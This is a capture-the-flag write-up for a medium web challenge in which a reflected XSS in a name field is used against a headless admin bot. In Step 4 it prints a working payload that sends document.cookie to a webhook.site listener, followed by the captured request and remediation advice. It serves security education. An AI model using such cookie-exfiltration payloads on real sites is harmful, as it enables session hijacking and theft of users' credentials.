# XSS — Bot Cookie Exfiltration (PentestGarage CTF)

**Category:** Web Security
**Difficulty:** Medium
**Points:** 200
**Flag:** `ctf{xss_b0ts_and_wh4t_n0t}`

---

## Challenge Description

> User input is reflected without proper sanitization. Craft a successful
> Cross-Site Scripting payload and exploit the application's trust in
> user-supplied content.

**Target:** `http://ctf-akshay-xss-a92c2892.challenges.pentestgarage.com/`

---

## Recon

The homepage serves a simple form with one input (`name`) and two submit
actions:

```html
<form action="/" method="POST">
    <input type="text" name="name" id="name">
    <button type="submit" name="action" value="say_hello">Say Hello</button>
    <button type="submit" name="action" value="say_hello_admin">Say Hello to admin</button>
</form>
```

Two actions on the same field is the key signal: `say_hello` likely reflects
input back to *you*, while `say_hello_admin` likely reflects it to an
**automated admin session** — a classic bot-XSS setup.

---

## Step 1 — Confirm the reflection is unsanitized

```bash
curl -s -X POST http://ctf-akshay-xss-a92c2892.challenges.pentestgarage.com/ \
  -d "name=<test>&action=say_hello"
```

**Result:**
```html
<h1> Hello, <test> </h1>
```

`<test>` came back **raw**, not HTML-encoded (`&lt;test&gt;`). This confirms
a classic reflected XSS sink — any HTML/JS in `name` will be parsed and
executed by the browser rendering the page.

---

## Step 2 — Test the admin action

```bash
curl -s -X POST http://ctf-akshay-xss-a92c2892.challenges.pentestgarage.com/ \
  -d "name=<test>&action=say_hello_admin"
```

This returned the plain homepage — nothing reflected back to us directly.
This confirms `say_hello_admin` doesn't render our input to *us*; instead it
likely triggers a **server-side headless browser ("admin bot")** that visits
the `say_hello` rendering internally, using a session that holds the flag.

Since we can't see the bot's browser directly, we need the payload to
**exfiltrate data out-of-band** to somewhere we *can* see.

---

## Step 3 — Set up an out-of-band listener

Used [webhook.site](https://webhook.site) to generate a disposable, public
URL that logs every incoming HTTP request (headers, query params, body) in
real time on a dashboard — no server or open ports needed on our end.

Listener URL used:
```
https://webhook.site/8559f2b3-9802-4479-87c3-827c963d9c04
```

### Why webhook.site?

In XSS exploitation, once a payload executes in *someone else's* browser
(here, the admin bot's), you have no direct visibility into that session.
The standard trick is **out-of-band exfiltration**: make the payload send
the data you want (cookies, tokens, page content) as an HTTP request to a
URL you control. webhook.site is a zero-setup way to receive and inspect
that request instantly, which is ideal for CTFs where you may not have
inbound network access for your own listener.

---

## Step 4 — Craft and fire the payload

```bash
curl -s -X POST http://ctf-akshay-xss-a92c2892.challenges.pentestgarage.com/ \
  --data-urlencode "name=<script>fetch('https://webhook.site/8559f2b3-9802-4479-87c3-827c963d9c04?c='+document.cookie)</script>" \
  -d "action=say_hello_admin"
```

### Payload breakdown

| Component | Role |
|---|---|
| `curl -s -X POST .../` | Submits the form exactly like a real browser would |
| `--data-urlencode "name=..."` | Lets curl properly URL-encode special characters (`<`, `>`, `'`, `&`) in the payload so they survive transmission |
| `<script> ... </script>` | The XSS payload — becomes live, executable HTML because the app reflects `name` unsanitized |
| `fetch('https://webhook.site/ID?c='+document.cookie)` | Inside the victim's (bot's) browser, sends an async HTTP GET to our webhook, appending their cookies as a query string |
| `document.cookie` | Browser JS API reading all non-HttpOnly cookies visible to the current page — the data we're exfiltrating |
| `-d "action=say_hello_admin"` | Selects the server action that makes the internal admin bot load our payload — turning this from harmless reflected XSS into a real exploit against a privileged victim |

**Why it works:** the server trusts `name` completely and drops it straight
into `<h1>Hello, {name}</h1>` with no encoding. The `say_hello_admin` action
causes a headless browser (confirmed via its User-Agent, see below) to
render that same unsanitized HTML — so our `<script>` runs *in the bot's
session*, with access to *its* cookies, and ships them to our webhook.

---

## Step 5 — Capture the result

Within seconds, webhook.site logged an incoming request:

```
GET /8559f2b3-9802-4479-87c3-827c963d9c04?c=flag=ctf{xss_b0ts_and_wh4t_n0t}

Headers:
  user-agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36
              (KHTML, like Gecko) HeadlessChrome/88.0.4324.182 Safari/537.36
  referer: http://localhost:8080/
  origin: http://localhost:8080
  sec-fetch-mode: cors
  sec-fetch-site: cross-site
```

The `HeadlessChrome` user-agent and `localhost:8080` referer confirm this
was a server-side headless browser (Puppeteer/Playwright-style bot)
executing our injected `<script>` and exfiltrating its cookie — which the
challenge had planted as the flag in plaintext rather than behind a
session token.

**Flag:** `ctf{xss_b0ts_and_wh4t_n0t}`

---

## Root Cause

- No output encoding on the `name` parameter before reflecting it into
  HTML (missing HTML-entity escaping of `<`, `>`, `"`, `'`).
- No Content Security Policy (CSP) to restrict inline `<script>` execution
  or outbound `fetch()` calls.
- Cookie was not marked `HttpOnly`, so it was directly readable via
  `document.cookie` from injected JavaScript.

## Remediation

1. **Contextual output encoding** — HTML-encode all user input before
   inserting it into HTML (`<` → `&lt;`, `>` → `&gt;`, etc.), or use a
   templating engine that auto-escapes by default.
2. **Content Security Policy** — a strict CSP (e.g. `script-src 'self'`)
   would have blocked both the inline `<script>` tag and the `fetch()`
   call to an external origin.
3. **`HttpOnly` cookies** — sensitive cookies/tokens should be inaccessible
   to JavaScript entirely.
4. **Input validation** — reject or strip disallowed characters where the
   input doesn't need to contain HTML at all (e.g. a "name" field never
   needs `<script>` tags).

---

## Tools Used

- `curl` — crafting and sending raw HTTP requests
- [webhook.site](https://webhook.site) — out-of-band data exfiltration /
  request inspection
